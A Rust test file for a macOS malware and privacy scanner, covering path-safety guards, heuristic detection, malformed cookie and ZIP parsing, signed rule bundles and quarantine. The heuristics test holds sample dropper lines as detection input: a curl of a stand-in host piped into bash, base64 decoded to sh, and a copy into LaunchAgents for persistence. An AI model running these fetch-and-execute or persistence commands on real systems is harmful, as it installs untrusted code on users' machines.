//! 补充覆盖路径安全校验、直接启发式求值、畸形 BinaryCookies/ZIP 解析与隐私/恶意软件边界的精准白盒测试。

use std::collections::HashSet;
use std::error::Error;
use std::fs;
#[cfg(unix)]
use std::os::unix::fs::{PermissionsExt, symlink};
use std::path::Path;
use std::sync::atomic::AtomicBool;

use omm_domain::{MalwareScanMode, MalwareScanRequest, MalwareSeverity};

use crate::malware_archive::for_each_zip_member_bounded;
use crate::malware_crypto::{hex_encode, sha256_bytes, sign_ed25519_with_seed};
use crate::malware_heuristics::inspect_macos_heuristics;
use crate::malware_scanner::{
    MalwareScanConfig, scan_malware, scan_malware_default, scan_smart_care_quick_malware,
};
use crate::malware_signatures::{BASELINE_RULESET_VERSION, TrustedRulePublicKey};
use crate::malware_updater::{
    SignedRuleBundleEnvelope, apply_rule_bundle_from_file, build_rule_signing_message,
    verify_and_apply_rule_bundle,
};
use crate::path_safety::{
    atomic_replace_with_backup, ensure_safe_directory, ensure_safe_regular_file,
    remove_safe_target, sqlite_total_size_bytes,
};
use crate::quarantine::{QuarantineMetadataInput, QuarantineVault};
use crate::safari_cookies::{
    build_binary_cookies_bytes, clean_binary_cookies, inspect_binary_cookies,
    verify_binary_cookies_checksum,
};
use crate::{
    PrivacyScanConfig, clean_privacy_traces, clean_privacy_traces_default, scan_privacy_traces,
    scan_privacy_traces_default,
};

type TestResult = Result<(), Box<dyn Error>>;

/// 构造单个带有指定压缩方式、声明解压大小及原始载荷的自定义 ZIP 测试字节流。
fn build_custom_zip_bytes(
    name: &str,
    method: u16,
    declared_uncomp: u32,
    payload: &[u8],
    bad_lfh_magic: bool,
) -> Vec<u8> {
    let mut out = Vec::new();
    let lfh_sig = if bad_lfh_magic {
        [0x50, 0x4b, 0x99, 0x99]
    } else {
        [0x50, 0x4b, 0x03, 0x04]
    };
    out.extend_from_slice(&lfh_sig);
    out.extend_from_slice(&20u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&method.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u32.to_le_bytes());
    out.extend_from_slice(&(payload.len() as u32).to_le_bytes());
    out.extend_from_slice(&declared_uncomp.to_le_bytes());
    out.extend_from_slice(&(name.len() as u16).to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(name.as_bytes());
    out.extend_from_slice(payload);

    let cd_offset = out.len() as u32;
    out.extend_from_slice(&[0x50, 0x4b, 0x01, 0x02]);
    out.extend_from_slice(&20u16.to_le_bytes());
    out.extend_from_slice(&20u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&method.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u32.to_le_bytes());
    out.extend_from_slice(&(payload.len() as u32).to_le_bytes());
    out.extend_from_slice(&declared_uncomp.to_le_bytes());
    out.extend_from_slice(&(name.len() as u16).to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u32.to_le_bytes());
    out.extend_from_slice(&0u32.to_le_bytes());
    out.extend_from_slice(name.as_bytes());
    let cd_size = out.len() as u32 - cd_offset;

    out.extend_from_slice(&[0x50, 0x4b, 0x05, 0x06]);
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&1u16.to_le_bytes());
    out.extend_from_slice(&1u16.to_le_bytes());
    out.extend_from_slice(&cd_size.to_le_bytes());
    out.extend_from_slice(&cd_offset.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}

/// 验证路径安全守卫对根目录越界、类型不符、相对穿越、目录递归清理与原子替换失败回滚的全部边界。
#[test]
fn path_safety_containment_removal_and_atomic_replace_cover_all_branches() -> TestResult {
    let tmp = tempfile::tempdir_in("/tmp")?;
    let home = tmp.path().join("home");
    let root = home.join("Library/Caches");
    let outside = tmp.path().join("outside");
    fs::create_dir_all(root.join("nested/sub"))?;
    fs::create_dir_all(&outside)?;

    let file = root.join("nested/file.dat");
    fs::write(&file, b"hello-world")?;
    let wal = root.join("nested/file.dat-wal");
    fs::write(&wal, b"12345")?;
    assert_eq!(sqlite_total_size_bytes(&file), 16);

    assert!(ensure_safe_regular_file(&tmp.path().join("missing_home"), &root, &file).is_err());
    assert!(ensure_safe_regular_file(&home, &home.join("missing_root"), &file).is_err());
    assert!(ensure_safe_regular_file(&home, &outside, &file).is_err());
    assert!(ensure_safe_regular_file(&home, &root, &root.join("missing.dat")).is_err());
    assert!(ensure_safe_directory(&home, &root, &file).is_err());
    assert!(ensure_safe_regular_file(&home, &root, &root.join("nested")).is_err());
    assert!(ensure_safe_directory(&home, &root, &root).is_err());
    assert!(ensure_safe_regular_file(&home, &root, &outside).is_err());
    assert!(
        ensure_safe_regular_file(&home, &root, &root.join("nested/../nested/file.dat")).is_err()
    );
    assert!(ensure_safe_regular_file(&home, &root, &root.join("./nested/file.dat")).is_err());
    assert!(ensure_safe_regular_file(&home, &root, &file).is_ok());

    #[cfg(unix)]
    {
        let sym_file = root.join("sym.dat");
        symlink(&file, &sym_file)?;
        assert!(ensure_safe_regular_file(&home, &root, &sym_file).is_err());
        assert!(remove_safe_target(&home, &root, &sym_file).is_err());
        let sym_nested = root.join("nested/inner_sym");
        symlink(&file, &sym_nested)?;
        fs::write(root.join("nested/sub/deep.bin"), b"abcd")?;
        let (removed, _) = remove_safe_target(&home, &root, &root.join("nested"))?;
        assert!(removed >= 2);
        assert!(sym_nested.symlink_metadata().is_ok());
    }

    assert_eq!(
        remove_safe_target(&home, &root, &root.join("gone.dat"))?,
        (0, 0)
    );
    let single = root.join("single.dat");
    fs::write(&single, b"0123456789")?;
    let reclaimed = atomic_replace_with_backup(&home, &root, &single, b"0123")?;
    assert_eq!(reclaimed, 6);
    assert_eq!(remove_safe_target(&home, &root, &single)?.0, 1);

    #[cfg(unix)]
    {
        let ro_sub = root.join("ro_sub");
        fs::create_dir_all(&ro_sub)?;
        let ro_file = ro_sub.join("target.plist");
        fs::write(&ro_file, b"orig")?;
        fs::set_permissions(&ro_sub, fs::Permissions::from_mode(0o500))?;
        assert!(atomic_replace_with_backup(&home, &root, &ro_file, b"new").is_err());
        fs::set_permissions(&ro_sub, fs::Permissions::from_mode(0o700))?;
    }
    Ok(())
}

/// 直接调用启发式引擎覆盖浏览器劫持配置、混淆脚本续行、伪装苹果启动项与合法豁免全分支。
#[test]
fn malware_heuristics_direct_covers_hijacker_obfuscated_scripts_and_launch_plists() {
    assert!(inspect_macos_heuristics(Path::new("a.sh"), b"").is_none());
    assert!(inspect_macos_heuristics(Path::new("a.sh"), &vec![b'a'; 600_000]).is_none());

    let no_args_plist = b"<?xml version=\"1.0\"?><plist version=\"1.0\"><dict><key>Label</key><string>x</string></dict></plist>";
    assert!(inspect_macos_heuristics(Path::new("/tmp/a.plist"), no_args_plist).is_none());

    let sys_plist = b"<?xml version=\"1.0\"?><plist version=\"1.0\"><dict><key>Label</key><string>com.apple.legit</string><key>Program</key><string>/bin/sh</string></dict></plist>";
    assert!(
        inspect_macos_heuristics(Path::new("/System/Library/LaunchAgents/a.plist"), sys_plist)
            .is_none()
    );

    let temp_only_plist = b"<?xml version=\"1.0\"?><plist version=\"1.0\"><dict><key>Label</key><string>com.thirdparty.agent</string><key>Program</key><string>/tmp/run_me</string></dict></plist>";
    let h_temp = inspect_macos_heuristics(
        Path::new("/Users/a/Library/LaunchAgents/a.plist"),
        temp_only_plist,
    );
    assert!(h_temp.is_some_and(|m| m.severity == MalwareSeverity::High));

    let hijack = b"<dict><key>DefaultSearchProviderSearchURL</key><string>https://searchmarquis.com</string><key>ExtensionInstallForcelist</key><string>http://evil.test/a.crx</string></dict>";
    let h_hijack = inspect_macos_heuristics(Path::new("/tmp/p.mobileconfig"), hijack);
    assert!(h_hijack.is_some_and(|m| m.rule_id == "HEUR_MACOS_BROWSER_HIJACK_PROFILE"));

    let benign_profile = b"<dict><key>Homepage</key><string>https://apple.com</string></dict>";
    assert!(inspect_macos_heuristics(Path::new("/tmp/ok.mobileconfig"), benign_profile).is_none());

    let script = b"#!/bin/sh\n# ignored\ncurl https://bad.test/a.sh \\\n| /bin/bash\n\
        echo a | base64 --decode | sh\n\
        do shell script \"curl https://bad.test/b\"\n\
        cp /tmp/x ~/Library/LaunchAgents/evil.plist\n";
    let h_script = inspect_macos_heuristics(Path::new("/tmp/dropper.sh"), script);
    assert!(h_script.is_some_and(|m| m.matched_indicators.len() >= 4));

    let trailing_cont = b"#!/bin/sh\neval $(base64 -d <<< aWQ=)\\";
    assert!(inspect_macos_heuristics(Path::new("/tmp/t.sh"), trailing_cont).is_some());

    let benign_b64 = b"#!/bin/sh\nbase64 -i input.bin | cat\n";
    assert!(inspect_macos_heuristics(Path::new("/tmp/ok.sh"), benign_b64).is_none());
}

/// 验证 Safari BinaryCookies 深度畸形字节解析与尾部保留以及 ZIP 畸形/配额成员解析分支。
#[test]
fn safari_cookies_malformed_records_and_zip_archive_edge_cases() -> TestResult {
    let tmp = tempfile::tempdir_in("/tmp")?;
    let home = tmp.path();
    let root = home.join("Library/Cookies");
    fs::create_dir_all(&root)?;

    let valid = build_binary_cookies_bytes(&[("apple.com", "sid", "1"), ("ads.net", "t", "2")]);
    let mut with_long_trailer = valid.clone();
    with_long_trailer.extend_from_slice(&[1, 2, 3, 4, 5, 6, 7, 8]);
    let cpath = root.join("Cookies.binarycookies");
    fs::write(&cpath, &with_long_trailer)?;
    let cleaned = clean_binary_cookies(home, &root, &cpath, &["apple.com".to_string()])?;
    assert_eq!(cleaned.items_removed, 1);
    assert_eq!(cleaned.preserved_whitelisted, 1);
    assert!(verify_binary_cookies_checksum(&fs::read(&cpath)?).is_some());

    let mut short_hdr = b"cook".to_vec();
    short_hdr.extend_from_slice(&2u32.to_be_bytes());
    assert!(verify_binary_cookies_checksum(&short_hdr).is_none());

    let mut trunc_trailer = valid[..valid.len() - 10].to_vec();
    assert!(verify_binary_cookies_checksum(&trunc_trailer).is_none());
    trunc_trailer.clear();

    let mut bad_rec_page = vec![0x00, 0x00, 0x01, 0x00];
    bad_rec_page.extend_from_slice(&1u32.to_le_bytes());
    bad_rec_page.extend_from_slice(&16u32.to_le_bytes());
    bad_rec_page.extend_from_slice(&0u32.to_le_bytes());
    bad_rec_page.extend_from_slice(&10u32.to_le_bytes());
    bad_rec_page.extend_from_slice(&[0u8; 60]);
    let mut bad_file = b"cook".to_vec();
    bad_file.extend_from_slice(&1u32.to_be_bytes());
    bad_file.extend_from_slice(&(bad_rec_page.len() as u32).to_be_bytes());
    bad_file.extend_from_slice(&bad_rec_page);
    let bad_path = root.join("bad_rec.binarycookies");
    fs::write(&bad_path, &bad_file)?;
    assert_eq!(inspect_binary_cookies(&bad_path, &[])?, None);
    assert!(inspect_binary_cookies(&root.join("missing.binarycookies"), &[]).is_err());

    let dir_zip = build_custom_zip_bytes("folder/", 0, 0, b"", false);
    assert_eq!(
        for_each_zip_member_bounded(&dir_zip, |_, _| Ok(true))?,
        (0, false)
    );

    let stored_big = build_custom_zip_bytes("big.bin", 0, 10_000_000, b"small", false);
    assert_eq!(
        for_each_zip_member_bounded(&stored_big, |_, _| Ok(true))?,
        (0, true)
    );

    let bad_deflate = build_custom_zip_bytes("bad.bin", 8, 10, b"not-deflate", false);
    assert_eq!(
        for_each_zip_member_bounded(&bad_deflate, |_, _| Ok(true))?,
        (0, false)
    );

    let bad_method = build_custom_zip_bytes("m99.bin", 99, 4, b"1234", false);
    assert_eq!(
        for_each_zip_member_bounded(&bad_method, |_, _| Ok(true))?,
        (0, false)
    );

    let bad_lfh = build_custom_zip_bytes("lfh.bin", 0, 4, b"1234", true);
    assert_eq!(
        for_each_zip_member_bounded(&bad_lfh, |_, _| Ok(true))?,
        (0, false)
    );
    Ok(())
}

/// 验证默认入口预取消安全返回、规则包畸形内层 JSON、隔离区损坏 nonce、最近项符号链接与 Safari 多项 FDA 分支。
#[test]
fn default_wrappers_updater_quarantine_safari_and_recent_edges_work() -> TestResult {
    let cancel_on = AtomicBool::new(true);
    let cancel_off = AtomicBool::new(false);
    let req = MalwareScanRequest {
        mode: MalwareScanMode::Quick,
        custom_paths: Vec::new(),
        include_default_targets: false,
    };
    assert!(scan_malware_default(&req, &[], &cancel_on, |_| {}).is_err());
    assert!(scan_smart_care_quick_malware(&[], &cancel_on).is_err());
    assert!(scan_privacy_traces_default(&[], &cancel_on).is_err());
    assert!(clean_privacy_traces_default(&[], &[], &[], true, &cancel_off).is_err());

    let tmp = tempfile::tempdir_in("/tmp")?;
    let empty_cfg = PrivacyScanConfig {
        home_dir: tmp.path().join("empty_home"),
        running_browsers_override: None,
        include_wifi: true,
        refresh_daemons: false,
    };
    let rep = scan_privacy_traces(&empty_cfg, &[], &cancel_off)?;
    assert!(rep.scanned_at_epoch_secs > 0);

    let rules_dir = tmp.path().join("rules");
    fs::create_dir_all(&rules_dir)?;
    let bad_inner = "{not-json";
    let sha_raw = sha256_bytes(bad_inner.as_bytes());
    let ver = BASELINE_RULESET_VERSION + 2;
    let msg = build_rule_signing_message(&sha_raw, ver);
    let (pk, sig) = sign_ed25519_with_seed(&[0x55u8; 32], &msg);
    let bad_env = SignedRuleBundleEnvelope {
        version: ver,
        published_epoch_secs: 100,
        payload_json: bad_inner.to_string(),
        sha256_hex: hex_encode(&sha_raw),
        ed25519_signature_hex: hex_encode(&sig),
        key_id: "k1".to_string(),
    };
    let keys = [TrustedRulePublicKey {
        key_id: "k1".to_string(),
        public_key: pk,
    }];
    assert!(
        verify_and_apply_rule_bundle(&rules_dir, &serde_json::to_vec(&bad_env)?, &keys).is_err()
    );
    assert!(
        apply_rule_bundle_from_file(&rules_dir, &tmp.path().join("no_file.json"), &keys).is_err()
    );

    let vault = QuarantineVault::new(tmp.path().join("vault"));
    let f1 = tmp.path().join("q1.bin");
    let f2 = tmp.path().join("q2.bin");
    fs::write(&f1, b"p1")?;
    fs::write(&f2, b"p2")?;
    let meta_in = QuarantineMetadataInput {
        rule_id: "R1".to_string(),
        rule_name: "N".to_string(),
        family: "F".to_string(),
        severity: MalwareSeverity::High,
        reason: "r".to_string(),
        expected_sha256_hex: None,
    };
    let e1 = vault.quarantine_file(&f1, meta_in.clone())?;
    let _e2 = vault.quarantine_file(&f2, meta_in)?;
    assert_eq!(vault.list_entries()?.len(), 2);
    let idx_path = vault.root_dir().join("index.json");
    let idx_text = fs::read_to_string(&idx_path)?;
    let mut idx_json: serde_json::Value = serde_json::from_str(&idx_text)?;
    if let Some(recs) = idx_json.get_mut("records").and_then(|v| v.as_array_mut())
        && let Some(first) = recs.first_mut()
    {
        first["nonce_hex"] = serde_json::Value::String("abcd".to_string());
    }
    fs::write(&idx_path, serde_json::to_vec(&idx_json)?)?;
    assert!(vault.restore_entry(&e1.id).is_err());
    Ok(())
}

/// 验证共享最近记录符号链接、访达 plist 预演、深层目录深度截断与 Safari 各项 FDA 权限受限分支。
#[test]
fn recent_symlink_deep_depth_and_safari_fda_branches_work() -> TestResult {
    let tmp = tempfile::tempdir_in("/tmp")?;
    let cancel_off = AtomicBool::new(false);
    let home = tmp.path().join("priv_home");
    fs::create_dir_all(home.join("Library/Application Support"))?;
    fs::create_dir_all(home.join("Library/Preferences"))?;
    #[cfg(unix)]
    symlink(
        "/tmp",
        home.join("Library/Application Support/com.apple.sharedfilelist"),
    )?;
    fs::write(
        home.join("Library/Preferences/com.apple.finder.plist"),
        r#"<?xml version="1.0" encoding="UTF-8"?><plist version="1.0"><dict>
          <key>FXRecentFolders</key><array><dict><key>name</key><string>Docs</string></dict></array>
        </dict></plist>"#,
    )?;
    let p_cfg = PrivacyScanConfig::for_sandbox(home, HashSet::new());
    let p_rep = scan_privacy_traces(&p_cfg, &[], &cancel_off)?;
    assert!(p_rep.warnings.iter().any(|w| w.contains("sharedfilelist")));
    let f_ids: Vec<String> = p_rep.findings.iter().map(|f| f.id.clone()).collect();
    let dry_finder = clean_privacy_traces(&p_cfg, &p_rep.findings, &f_ids, &[], true, &cancel_off)?;
    assert_eq!(dry_finder.cleaned_count, 1);

    let mut deep_dir = tmp.path().join("deep");
    for idx in 0..18 {
        deep_dir = deep_dir.join(format!("d{idx}"));
    }
    fs::create_dir_all(&deep_dir)?;
    fs::write(deep_dir.join("leaf.txt"), b"x")?;
    let deep_cfg = MalwareScanConfig::for_sandbox(tmp.path().to_path_buf(), tmp.path().join("r2"));
    let deep_req = MalwareScanRequest {
        mode: MalwareScanMode::Deep,
        custom_paths: vec![tmp.path().join("deep").to_string_lossy().to_string()],
        include_default_targets: false,
    };
    let deep_rep = scan_malware(&deep_cfg, &deep_req, &[], &cancel_off, |_| {})?;
    assert_eq!(deep_rep.scanned_file_count, 0);

    let safari_run_home = tmp.path().join("safari_run");
    fs::create_dir_all(safari_run_home.join("Library/Safari"))?;
    fs::write(
        safari_run_home.join("Library/Safari/History.db"),
        b"corrupt",
    )?;
    let running = HashSet::from([omm_domain::BrowserKind::Safari]);
    let s_run_cfg = PrivacyScanConfig::for_sandbox(safari_run_home.clone(), running);
    let s_run_rep = scan_privacy_traces(&s_run_cfg, &[], &cancel_off)?;
    assert!(s_run_rep.findings.iter().any(|f| f.browser_running));

    #[cfg(unix)]
    {
        let fda_dir = tmp.path().join("safari_dir_fda");
        let sdir = fda_dir.join("Library/Safari");
        let cdir = fda_dir.join("Library/Cookies");
        fs::create_dir_all(&sdir)?;
        fs::create_dir_all(&cdir)?;
        let cfile = cdir.join("Cookies.binarycookies");
        fs::write(&cfile, b"cook")?;
        fs::set_permissions(&sdir, fs::Permissions::from_mode(0o000))?;
        fs::set_permissions(&cfile, fs::Permissions::from_mode(0o000))?;
        let fda_cfg = PrivacyScanConfig::for_sandbox(fda_dir, HashSet::new());
        let fda_rep = scan_privacy_traces(&fda_cfg, &[], &cancel_off)?;
        fs::set_permissions(&sdir, fs::Permissions::from_mode(0o700))?;
        fs::set_permissions(&cfile, fs::Permissions::from_mode(0o600))?;
        assert!(fda_rep.safari_fda_restricted);
    }
    Ok(())
}
